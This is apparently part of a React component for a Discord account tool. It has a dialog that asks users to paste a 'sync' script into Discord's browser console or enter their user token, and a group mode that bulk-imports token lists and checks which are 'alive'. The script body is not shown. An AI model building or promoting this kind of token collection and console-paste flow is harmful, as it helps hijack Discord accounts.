                        <span className="inline-flex items-center rounded-full border border-white/15 bg-white/[0.05] px-2 py-0.5 font-mono text-[10px] text-zinc-200 tabular-nums">
                          {personalRemaining}/{personalQuota} Token
                        </span>
                      </div>

                      <p className="mt-1 truncate text-[11px] leading-snug text-zinc-400">
                        {lang === "vi"
                          ? "Mã hóa AES-256-GCM đầu cuối — đồng bộ qua Console hoặc dán Token trực tiếp"
                          : "End-to-end AES-256-GCM encryption — Console Auto-Sync or paste Token directly"}
                      </p>
                    </div>

                    <button
                      type="button"
                      aria-label="Close modal"
                      onClick={onClose}
                      className="rounded-full border border-white/15 bg-white/[0.05] p-1.5 text-zinc-300 transition-colors hover:bg-white/15 hover:text-white"
                    >
                      <X className="h-4 w-4" aria-hidden="true" />
                    </button>
                  </div>

                  {/* 2-Tab Switcher */}
                  <div className="mt-3 grid grid-cols-2 gap-1 rounded-xl border border-white/10 bg-[#12131a] p-1">
                    {(
                      [
                        {
                          id: "console" as const,
                          label: "Console Auto-Sync",
                          Icon: Terminal,
                        },
                        {
                          id: "manual" as const,
                          label:
                            lang === "vi"
                              ? "Dán Token trực tiếp"
                              : "Paste Token Directly",
                          Icon: KeyRound,
                        },
                      ] as const
                    ).map((tab) => {
                      const active = method === tab.id;
                      const Icon = tab.Icon;
                      return (
                        <button
                          key={tab.id}
                          type="button"
                          onClick={() => {
                            setTokenError(null);
                            setSyncError(null);
                            setMethod(tab.id);
                          }}
                          className={cn(
                            "relative flex h-8 items-center justify-center gap-1.5 rounded-lg text-xs font-semibold transition-colors",
                            active
                              ? "text-[#050505]"
                              : "text-zinc-400 hover:bg-white/[0.05] hover:text-white"
                          )}
                        >
                          {active && (
                            <m.span
                              layoutId="add-dialog-tab-pill"
                              transition={{
                                type: "spring",
                                stiffness: 420,
                                damping: 34,
                              }}
                              className="absolute inset-0 rounded-lg bg-white shadow-sm"
                            />
                          )}
                          <Icon
                            className="relative z-10 h-3.5 w-3.5 shrink-0"
                            aria-hidden="true"
                          />
                          <span className="relative z-10 truncate">
                            {tab.label}
                          </span>
                        </button>
                      );
                    })}
                  </div>
                </div>

                {/* Scrollable Body */}
                <div className="astra-scrollbar min-h-0 flex-1 overflow-y-auto px-5 py-3.5">
                  <AnimatePresence mode="wait">
                    {method === "console" ? (
                      <m.div
                        key="tab-console"
                        initial={{ opacity: 0, y: 8 }}
                        animate={{ opacity: 1, y: 0 }}
                        exit={{ opacity: 0, y: -8 }}
                        transition={{ duration: 0.18 }}
                        className="space-y-3"
                      >
                        <div className="grid gap-2 sm:grid-cols-3">
                          {personalSteps.map((s, idx) => (
                            <m.div
                              key={s.step}
                              initial={{ opacity: 0, y: 10 }}
                              animate={{ opacity: 1, y: 0 }}
                              whileHover={{ y: -2 }}
                              transition={{
                                delay: idx * 0.06,
                                duration: 0.24,
                                ease: [0.22, 1, 0.36, 1],
                              }}
                              className="rounded-xl border border-white/[0.08] bg-[#101219]/90 p-2.5 transition-colors hover:border-white/25"
                            >
                              <div className="font-mono text-[10px] font-semibold tabular-nums text-emerald-400/90">
                                {lang === "vi"
                                  ? `BƯỚC ${s.step}`
                                  : `STEP ${s.step}`}
                              </div>
                              <div className="mt-0.5 text-xs font-semibold text-white">
                                {s.title}
                              </div>
                              <p className="mt-0.5 text-[11px] leading-snug text-zinc-400">
                                {s.desc}
                              </p>
                            </m.div>
                          ))}
                        </div>

                        {/* Console Script Code Block */}
                        <div className="overflow-hidden rounded-xl border border-white/12 bg-black/80">
                          <div className="flex items-center justify-between border-b border-white/[0.08] bg-[#11131a]/85 px-3 py-1.5">
                            <span className="font-mono text-[11px] text-zinc-400">
                              javascript · Discord Console Auto-Sync
                            </span>
                            <m.button
                              type="button"
                              whileTap={{ scale: 0.96 }}
                              onClick={handleCopyConsole}
                              disabled={phase !== "ready"}
                              className={cn(
                                "inline-flex items-center gap-1.5 rounded-lg border px-2.5 py-1 font-mono text-[11px] font-medium transition-colors",
                                phase !== "ready"
                                  ? "cursor-not-allowed border-white/10 bg-white/[0.02] text-zinc-600"
                                  : copiedCode
                                    ? "border-emerald-500/40 bg-emerald-500/15 text-emerald-300"
                                    : "border-white/15 bg-white/[0.05] text-zinc-200 hover:border-white/35 hover:bg-white/10 hover:text-white"
                              )}
                            >
                              <AnimatePresence mode="wait">
                                {copiedCode ? (
                                  <m.span
                                    key="copied"
                                    initial={{ opacity: 0, scale: 0.85 }}
                                    animate={{ opacity: 1, scale: 1 }}
                                    exit={{ opacity: 0, scale: 0.85 }}
                                    transition={{ duration: 0.14 }}
                                    className="inline-flex items-center gap-1.5"
                                  >
                                    <Check
                                      className="h-3 w-3"
                                      aria-hidden="true"
                                    />
                                    <span>
                                      {lang === "vi"
                                        ? "Đã copy Script"
                                        : "Script Copied"}
                                    </span>
                                  </m.span>
                                ) : phase === "loading" ? (
                                  <m.span
                                    key="loading"
                                    initial={{ opacity: 0 }}
                                    animate={{ opacity: 1 }}
                                    exit={{ opacity: 0 }}
                                    transition={{ duration: 0.14 }}
                                    className="inline-flex items-center gap-1.5"
                                  >
                                    <Loader2
                                      className="h-3 w-3 animate-spin"
                                      aria-hidden="true"
                                    />
                                    <span>
                                      {lang === "vi"
                                        ? "Đang tạo phiên..."
                                        : "Creating session..."}
                                    </span>
                                  </m.span>
                                ) : (
                                  <m.span
                                    key="copy"
                                    initial={{ opacity: 0, scale: 0.9 }}
                                    animate={{ opacity: 1, scale: 1 }}
                                    exit={{ opacity: 0, scale: 0.9 }}
                                    transition={{ duration: 0.14 }}
                                    className="inline-flex items-center gap-1.5"
                                  >
                                    <Copy
                                      className="h-3 w-3"
                                      aria-hidden="true"
                                    />
                                    <span>
                                      {lang === "vi"
                                        ? "Copy Script đồng bộ"
                                        : "Copy Sync Script"}
                                    </span>
                                  </m.span>
                                )}
                              </AnimatePresence>
                            </m.button>
                          </div>

                          <pre className="astra-scrollbar max-h-[140px] overflow-auto px-3.5 py-2.5 font-mono text-[11px] leading-snug text-zinc-200">
                            <code>{consoleScript}</code>
                          </pre>
                        </div>

                        <div className="flex flex-wrap items-center justify-between gap-2">
                          <a
                            href="https://discord.com/app"
                            target="_blank"
                            rel="noreferrer"
                            className="inline-flex h-8 items-center gap-1.5 rounded-lg border border-white/12 bg-[#12141c] px-3 text-xs font-medium text-zinc-200 transition-colors hover:border-white/30 hover:bg-white/10 hover:text-white"
                          >
                            <ExternalLink className="h-3.5 w-3.5" />
                            <span>
                              {lang === "vi"
                                ? "Mở discord.com/app"
                                : "Open discord.com/app"}
                            </span>
                          </a>

                          <span className="font-mono text-[11px] text-zinc-500">
                            {lang === "vi" ? "Phím tắt:" : "Shortcut:"}{" "}
                            <kbd className="rounded border border-white/15 bg-white/[0.06] px-1.5 py-0.5 text-[10px] text-zinc-300">
                              Ctrl
                            </kbd>{" "}
                            +{" "}
                            <kbd className="rounded border border-white/15 bg-white/[0.06] px-1.5 py-0.5 text-[10px] text-zinc-300">
                              Shift
                            </kbd>{" "}
                            +{" "}
                            <kbd className="rounded border border-white/15 bg-white/[0.06] px-1.5 py-0.5 text-[10px] text-zinc-300">
                              J
                            </kbd>
                          </span>
                        </div>

                        {syncError && (
                          <p
                            role="alert"
                            className="rounded-xl border border-red-500/30 bg-red-500/10 px-3 py-2 text-xs text-red-300"
                          >
                            {syncError}
                          </p>
                        )}
                      </m.div>
                    ) : (
                      <m.form
                        key="tab-manual"
                        initial={{ opacity: 0, y: 8 }}
                        animate={{ opacity: 1, y: 0 }}
                        exit={{ opacity: 0, y: -8 }}
                        transition={{ duration: 0.18 }}
                        onSubmit={handleSubmitManual}
                        className="space-y-3"
                      >
                        <div className="rounded-2xl border border-white/10 bg-[#12141c]/90 p-4">
                          <label
                            htmlFor="dialog-manual-token"
                            className="text-sm font-semibold text-white"
                          >
                            {lang === "vi"
                              ? "Dán Discord User Token"
                              : "Paste Discord User Token"}
                          </label>
                          <p className="mt-1 text-xs leading-relaxed text-zinc-400">
                            {lang === "vi"
                              ? "Token được xác thực trực tiếp với Discord API (/users/@me) để lấy đúng thông tin tài khoản của bạn."
                              : "Token is verified directly against Discord API (/users/@me) to link your account."}
                          </p>

                          <div className="mt-3 flex flex-col gap-2.5 sm:flex-row sm:items-center">
                            <div className="relative flex-1">
                              <input
                                id="dialog-manual-token"
                                type={showManualToken ? "text" : "password"}
                                value={manualToken}
                                onChange={(e) => setManualToken(e.target.value)}
                                placeholder={
                                  lang === "vi"
                                    ? "Dán user token Discord vào đây..."
                                    : "Paste Discord user token here..."
                                }
                                autoComplete="off"
                                spellCheck={false}
                                className="h-10 w-full rounded-xl border border-white/12 bg-black/50 pl-3.5 pr-10 font-mono text-xs text-white placeholder:font-sans placeholder:text-zinc-500 focus:border-white/40 focus:outline-none"
                              />
                              <button
                                type="button"
                                onClick={() => setShowManualToken((v) => !v)}
                                aria-label={
                                  showManualToken
                                    ? lang === "vi"
                                      ? "Ẩn token"
                                      : "Hide token"
                                    : lang === "vi"
                                      ? "Hiện token"
                                      : "Show token"
                                }
                                className="absolute right-2.5 top-1/2 -translate-y-1/2 text-zinc-400 transition-colors hover:text-white"
                              >
                                {showManualToken ? (
                                  <EyeOff
                                    className="h-4 w-4"
                                    aria-hidden="true"
                                  />
                                ) : (
                                  <Eye className="h-4 w-4" aria-hidden="true" />
                                )}
                              </button>
                            </div>

                            <button
                              type="submit"
                              disabled={tokenBusy || !manualToken.trim()}
                              className="inline-flex h-10 shrink-0 items-center justify-center gap-1.5 rounded-full bg-white px-5 text-xs font-semibold text-[#050505] transition-colors hover:bg-zinc-200 disabled:cursor-not-allowed disabled:bg-white/20 disabled:text-zinc-500"
                            >
                              {tokenBusy ? (
                                <>
                                  <Loader2
                                    className="h-3.5 w-3.5 animate-spin"
                                    aria-hidden="true"
                                  />
                                  <span>
                                    {lang === "vi"
                                      ? "Đang xác thực..."
                                      : "Verifying..."}
                                  </span>
                                </>
                              ) : lang === "vi" ? (
                                "Lưu Token"
                              ) : (
                                "Save Token"
                              )}
                            </button>
                          </div>

                          {tokenError && (
                            <p
                              role="alert"
                              className="mt-3 rounded-xl border border-red-500/30 bg-red-500/10 px-3.5 py-2 text-xs text-red-300"
                            >
                              {tokenError}
                            </p>
                          )}
                        </div>
                      </m.form>
                    )}
                  </AnimatePresence>
                </div>

                {/* Pinned Footer Live Handshake Bar */}
                <div className="shrink-0 flex flex-wrap items-center justify-between gap-2 border-t border-white/[0.08] bg-[#090a0e]/85 px-5 py-2.5 text-xs text-zinc-400">
                  <AnimatePresence mode="wait">
                    <m.div
                      key={phase}
                      initial={{ opacity: 0, y: 4 }}
                      animate={{ opacity: 1, y: 0 }}
                      exit={{ opacity: 0, y: -4 }}
                      transition={{ duration: 0.16 }}
                      className="flex items-center gap-2"
                    >
                      {phase === "ready" ? (
                        <>
                          <Loader2
                            className="h-3.5 w-3.5 animate-spin text-emerald-400"
                            aria-hidden="true"
                          />
                          <span>
                            {lang === "vi"
                              ? "Đang lắng nghe tín hiệu đồng bộ mã hóa..."
                              : "Listening for encrypted sync signal..."}
                          </span>
                        </>
                      ) : phase === "expired" ? (
                        <span className="text-amber-300">
                          {lang === "vi"
                            ? "Phiên đồng bộ đã hết hạn."
                            : "Pairing session expired."}
                        </span>
                      ) : (
                        <span className="inline-flex items-center gap-1.5">
                          <ShieldCheck
                            className="h-3.5 w-3.5 text-emerald-400/80"
                            aria-hidden="true"
                          />
                          <span>
                            {lang === "vi"
                              ? "Đang khởi tạo khóa phiên..."
                              : "Initializing session key..."}
                          </span>
                        </span>
                      )}
                    </m.div>
                  </AnimatePresence>

                  <m.button
                    type="button"
                    whileTap={{ scale: 0.96 }}
                    onClick={handleRefreshSession}
                    className="group/refresh inline-flex h-7 items-center gap-1.5 rounded-lg border border-white/10 bg-white/[0.04] px-2.5 text-xs font-medium text-zinc-300 transition-colors hover:border-white/25 hover:bg-white/[0.08] hover:text-white"
                  >
                    <RefreshCw
                      className={cn(
                        "h-3 w-3 transition-transform duration-300 group-hover/refresh:-rotate-90",
                        phase === "loading" && "animate-spin"
                      )}
                      aria-hidden="true"
                    />
                    <span>
                      {phase === "expired"
                        ? lang === "vi"
                          ? "Tạo lại phiên"
                          : "New Session"
                        : lang === "vi"
                          ? "Làm mới phiên"
                          : "Refresh Session"}
                    </span>
                  </m.button>
                </div>
              </m.div>
            )
          ) : (
            /* GROUP MODE: Port of astra-afterlife AddTokensDialog */
            <m.div
              key="dialog-group"
              role="dialog"
              aria-modal="true"
              aria-labelledby="add-group-tokens-title"
              initial={{ opacity: 0, scale: 0.94, y: 18, filter: "blur(6px)" }}
              animate={{ opacity: 1, scale: 1, y: 0, filter: "blur(0px)" }}
              exit={{ opacity: 0, scale: 0.94, y: 12, filter: "blur(4px)" }}
              transition={{ type: "spring", stiffness: 340, damping: 28 }}
              className="mono-card relative flex max-h-[calc(100dvh-2rem)] w-full max-w-xl flex-col overflow-hidden rounded-[26px] border border-white/15 bg-[#07080c]/95 text-white shadow-[0_28px_80px_rgba(0,0,0,0.88),inset_0_1px_0_rgba(255,255,255,0.08)] backdrop-blur-2xl"
            >
              <div
                aria-hidden="true"
                className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-white/80 to-transparent"
              />

              {/* Group Header */}
              <div className="shrink-0 border-b border-white/[0.08] bg-[#090a0e]/90 px-5 py-3.5">
                <div className="flex items-start justify-between gap-3">
                  <div>
                    <div className="flex items-center gap-2">
                      <h2
                        id="add-group-tokens-title"
                        className="text-base font-bold tracking-tight text-white"
                      >
                        {lang === "vi"
                          ? "Thêm danh sách Token vào Nhóm"
                          : "Import Discord Tokens to Group"}
                      </h2>
                      <span className="inline-flex items-center gap-1 rounded-full border border-white/15 bg-white/[0.05] px-2.5 py-0.5 font-mono text-[10px] text-zinc-300">
                        <Users className="h-3 w-3" aria-hidden="true" />
                        {lang === "vi"
                          ? `Còn ${groupRemaining}/${groupQuota}`
                          : `${groupRemaining}/${groupQuota} left`}
                      </span>
                    </div>
                    <p className="mt-1 text-[11px] leading-snug text-zinc-400">
                      {lang === "vi"
                        ? "Tải lên file .txt hoặc dán danh sách token (1 dòng = 1 token). Hệ thống xác thực trực tiếp từng token với Discord."
                        : "Upload a .txt file or paste tokens (one per line). Each token is verified directly with Discord."}
                    </p>
                  </div>

                  <button
                    type="button"
                    aria-label="Close modal"
                    onClick={onClose}
                    className="rounded-full border border-white/15 bg-white/[0.05] p-1.5 text-zinc-300 transition-colors hover:bg-white/15 hover:text-white"
                  >
                    <X className="h-4 w-4" aria-hidden="true" />
                  </button>
                </div>
              </div>

              <div className="astra-scrollbar min-h-0 flex-1 overflow-y-auto px-5 py-4">
                {groupPhase === "input" && (
                  <div className="flex flex-col gap-4">
                    <div>
                      <label
                        htmlFor="dialog-group-name"
                        className="mb-1.5 block text-xs font-medium text-zinc-300"
                      >
                        {lang === "vi" ? "Tên nhóm" : "Group name"}
                      </label>
                      <input
                        id="dialog-group-name"
                        type="text"
                        value={groupName}
                        onChange={(e) => setGroupName(e.target.value)}
                        placeholder={
                          lang === "vi" ? "vd: Team Meilys" : "e.g. Team Meilys"
                        }
                        className="h-10 w-full rounded-xl border border-white/12 bg-black/50 px-3.5 text-xs text-white placeholder:text-zinc-500 focus:border-white/40 focus:outline-none"
                      />
                    </div>

                    {/* Upload — hidden once user starts pasting */}
                    <div
                      className={cn(
                        "flex flex-col gap-2 overflow-hidden transition-all duration-300",
                        groupInputMode === "paste"
                          ? "pointer-events-none max-h-0 opacity-0"
                          : "max-h-64 opacity-100"
                      )}
                    >
                      <span className="flex items-center gap-1.5 text-xs font-medium text-zinc-300">
                        <Upload className="h-3.5 w-3.5" aria-hidden="true" />
                        {lang === "vi"
                          ? "Tải file token (.txt / .bin)"
                          : "Upload token file (.txt / .bin)"}
                      </span>

                      {fileName ? (
                        <div className="flex items-center justify-between gap-3 rounded-xl border border-emerald-500/35 bg-emerald-500/10 px-3.5 py-2.5 text-xs text-emerald-200">
                          <span className="truncate font-mono">{fileName}</span>
                          <button
                            type="button"
                            onClick={clearFile}
                            aria-label="Clear file"
                            className="rounded-lg p-1 text-zinc-300 hover:bg-white/10 hover:text-white"
                          >
                            <X className="h-4 w-4" aria-hidden="true" />
                          </button>
                        </div>
                      ) : (
                        <button
                          type="button"
                          onClick={() => fileInputRef.current?.click()}
                          onDragOver={(e) => {
                            e.preventDefault();
                            setDragOver(true);
                          }}
                          onDragLeave={() => setDragOver(false)}
                          onDrop={handleDrop}
                          className={cn(
                            "flex flex-col items-center justify-center gap-2 rounded-2xl border border-dashed py-7 text-xs transition-colors",
                            dragOver
                              ? "border-emerald-400 bg-emerald-500/10 text-emerald-300"
                              : "border-white/20 bg-black/40 text-zinc-400 hover:border-white/45 hover:text-white"
                          )}
                        >
                          <Upload className="h-5 w-5" aria-hidden="true" />
                          <span>
                            {lang === "vi"
                              ? "Kéo thả hoặc bấm để chọn file danh sách token"
                              : "Drag & drop or click to choose a token file"}
                          </span>
                        </button>
                      )}

                      <input
                        ref={fileInputRef}
                        type="file"
                        accept=".txt,.bin,text/plain,application/octet-stream"
                        onChange={handleFileInput}
                        className="hidden"
                      />
                    </div>

                    {/* OR divider */}
                    <div
                      className={cn(
                        "flex items-center gap-3 overflow-hidden transition-all duration-300",
                        groupInputMode === "none"
                          ? "max-h-8 opacity-100"
                          : "max-h-0 opacity-0"
                      )}
                    >
                      <span className="h-px flex-1 bg-white/10" />
                      <span className="text-[11px] font-medium uppercase tracking-wider text-zinc-500">
                        {lang === "vi" ? "Hoặc" : "Or"}
                      </span>
                      <span className="h-px flex-1 bg-white/10" />
                    </div>

                    {/* Paste textarea — hidden once file is chosen */}
                    <div
                      className={cn(
                        "flex flex-col gap-2 overflow-hidden transition-all duration-300",
                        groupInputMode === "file"
                          ? "pointer-events-none max-h-0 opacity-0"
                          : "max-h-72 opacity-100"
                      )}
                    >
                      <label
                        htmlFor="dialog-group-paste"
                        className="text-xs font-medium text-zinc-300"
                      >
                        {lang === "vi"
                          ? "Dán danh sách Discord Token (1 dòng = 1 Token)"
                          : "Paste Discord Tokens (1 per line)"}
                      </label>
                      <textarea
                        id="dialog-group-paste"
                        rows={5}
                        value={groupText}
                        onChange={(e) => setGroupText(e.target.value)}
                        placeholder={placeholder}
                        spellCheck={false}
                        autoComplete="off"
                        className="astra-scrollbar w-full resize-none rounded-2xl border border-white/12 bg-black/55 px-3.5 py-3 font-mono text-xs text-white placeholder:text-zinc-600 focus:border-white/40 focus:outline-none"
                      />
                    </div>

                    {groupError && (
                      <p
                        role="alert"
                        className="rounded-xl border border-red-500/30 bg-red-500/10 px-3.5 py-2 text-xs text-red-300"
                      >
                        {groupError}
                      </p>
                    )}

                    <div className="flex flex-wrap items-center justify-between gap-3 pt-1">
                      <div className="text-xs text-zinc-400">
                        {candidates.length > 0 && (
                          <span>
                            {lang === "vi"
                              ? `${validCount} hợp lệ cấu trúc`
                              : `${validCount} valid shape`}
                            {malformedCount > 0 && (
                              <span className="text-red-400">
                                {" · "}
                                {lang === "vi"
                                  ? `${malformedCount} sai định dạng`
                                  : `${malformedCount} malformed`}
                              </span>
                            )}
                            {validCount > groupRemaining && (
                              <span className="text-amber-300">
                                {" · "}
                                {lang === "vi"
                                  ? `Vượt hạn mức còn lại (${groupRemaining})`
                                  : `Exceeds remaining quota (${groupRemaining})`}
                              </span>
                            )}
                          </span>
                        )}
                      </div>

                      <div className="flex shrink-0 gap-2">
                        <button
                          type="button"
                          onClick={onClose}
                          className="inline-flex h-9 items-center justify-center rounded-full border border-white/15 bg-white/[0.04] px-4 text-xs font-medium text-zinc-300 transition-colors hover:bg-white/[0.09] hover:text-white"
                        >
                          {lang === "vi" ? "Hủy" : "Cancel"}
                        </button>
                        <button
                          type="button"
                          onClick={() => void handleGroupSubmit()}
                          disabled={validCount === 0}
                          className="inline-flex h-9 items-center justify-center rounded-full bg-white px-5 text-xs font-semibold text-[#050505] transition-colors hover:bg-zinc-200 disabled:cursor-not-allowed disabled:bg-white/20 disabled:text-zinc-500"
                        >
                          {lang === "vi"
                            ? "Xác thực & Tạo Nhóm"
                            : "Verify & Import"}
                        </button>
                      </div>
                    </div>
                  </div>
                )}

                {groupPhase === "verifying" && (
                  <div className="flex flex-col items-center justify-center gap-3 py-12 text-center">
                    <Loader2 className="h-6 w-6 animate-spin text-emerald-400" />
                    <p className="text-xs text-zinc-300">
                      {lang === "vi"
                        ? `Đang kiểm tra ${candidates.length} token với Discord API...`
                        : `Verifying ${candidates.length} token(s) against Discord API...`}
                    </p>
                  </div>
                )}

                {groupPhase === "done" && (
                  <div className="flex flex-col gap-3">
                    <div className="astra-scrollbar max-h-72 overflow-y-auto rounded-2xl border border-white/10 bg-[#12141c]">
                      {acceptedRows.map((row) => {
                        const label =
                          row.globalName || row.username || row.discordId || "";
                        return (
                          <div
                            key={`${row.index}-${row.discordId}`}
                            className="flex items-center gap-3 border-b border-white/[0.06] px-3.5 py-2.5 last:border-b-0"
                          >
                            {row.avatarUrl ? (
                              <Image
                                src={row.avatarUrl}
                                alt={label}
                                width={32}
                                height={32}
                                unoptimized={row.avatarUrl.includes(".gif")}
                                className="h-8 w-8 shrink-0 rounded-full border border-white/15 object-cover"
                              />
                            ) : (
                              <span className="flex h-8 w-8 shrink-0 items-center justify-center rounded-full bg-white/10 text-xs font-semibold text-white">
                                {label.slice(0, 2).toUpperCase()}
                              </span>
                            )}
                            <div className="min-w-0 flex-1">
                              <div className="truncate text-xs font-semibold text-white">
                                {label}
                              </div>
                              <div className="truncate font-mono text-[11px] text-zinc-400">
                                @{row.username} · {row.tokenMask}
                              </div>
                            </div>
                            <CheckCircle2 className="h-4 w-4 shrink-0 text-emerald-400" />
                          </div>
                        );
                      })}

                      {acceptedRows.length === 0 && (
                        <p className="py-6 text-center text-xs text-zinc-400">
                          {lang === "vi"
                            ? "Không có token nào được chấp nhận."
                            : "No accepted tokens."}
                        </p>
                      )}
                    </div>

                    {rejectedRows.length > 0 && (
                      <div className="rounded-2xl border border-red-500/30 bg-red-500/10">
                        <div className="flex items-center gap-2 border-b border-red-500/20 px-3.5 py-2 text-xs font-medium text-red-300">
                          <AlertCircle className="h-3.5 w-3.5" />
                          <span>
                            {lang === "vi"
                              ? `${rejectedRows.length} token bị từ chối`
                              : `${rejectedRows.length} rejected token(s)`}
                          </span>
                        </div>
                        <div className="astra-scrollbar max-h-36 overflow-y-auto">
                          {rejectedRows.map((row) => (
                            <div
                              key={row.index}
                              className="flex items-center justify-between gap-3 border-b border-red-500/10 px-3.5 py-1.5 text-xs last:border-b-0"
                            >
                              <span className="truncate font-mono text-zinc-300">
                                {row.discordId ??
                                  (lang === "vi"
                                    ? `Dòng #${row.index}`
                                    : `Line #${row.index}`)}
                              </span>
                              <span className="shrink-0 text-red-300">
                                {rejectReasonLabel(row.reason, lang)}
                              </span>
                            </div>
                          ))}
                        </div>
                      </div>
                    )}

                    <div className="flex flex-wrap items-center justify-between gap-3 pt-1">
                      <p className="text-xs text-zinc-400">
                        {groupSummary &&
                          (lang === "vi"
                            ? `Nhóm "${createdGroupTitle}": ${groupSummary.accepted} sống · ${groupSummary.rejected} từ chối`
                            : `Group "${createdGroupTitle}": ${groupSummary.accepted} alive · ${groupSummary.rejected} rejected`)}
                      </p>

                      <div className="flex gap-2">
                        {!createdGroupId && (
                          <button
                            type="button"
                            onClick={() => {
                              setGroupPhase("input");
                              setGroupError(null);
                            }}
                            className="inline-flex h-9 items-center justify-center rounded-full border border-white/15 bg-white/[0.04] px-4 text-xs font-medium text-zinc-200 transition-colors hover:bg-white/[0.09] hover:text-white"
                          >
                            {lang === "vi" ? "Quay lại chỉnh sửa" : "Edit List"}
                          </button>
                        )}
                        {createdGroupId ? (
                          <button
                            type="button"
                            onClick={() =>
                              onEnterDashboard("group", createdGroupId)
                            }
                            className="inline-flex h-9 items-center justify-center gap-1.5 rounded-full bg-white px-5 text-xs font-semibold text-[#050505] transition-colors hover:bg-zinc-200"
                          >
                            <span>
                              {lang === "vi"
                                ? "Tiếp tục vào Dashboard"
                                : "Continue to Dashboard"}
                            </span>
                            <ArrowRight className="h-3.5 w-3.5" />
                          </button>
                        ) : (
                          <button
                            type="button"
                            onClick={onClose}
                            className="inline-flex h-9 items-center justify-center rounded-full bg-white px-5 text-xs font-semibold text-[#050505] transition-colors hover:bg-zinc-200"
                          >
                            {lang === "vi" ? "Đóng" : "Close"}
                          </button>
                        )}
                      </div>
                    </div>
                  </div>
                )}
              </div>
            </m.div>
          )}
    </m.div>
  );
}

export default AddTokenDialog;
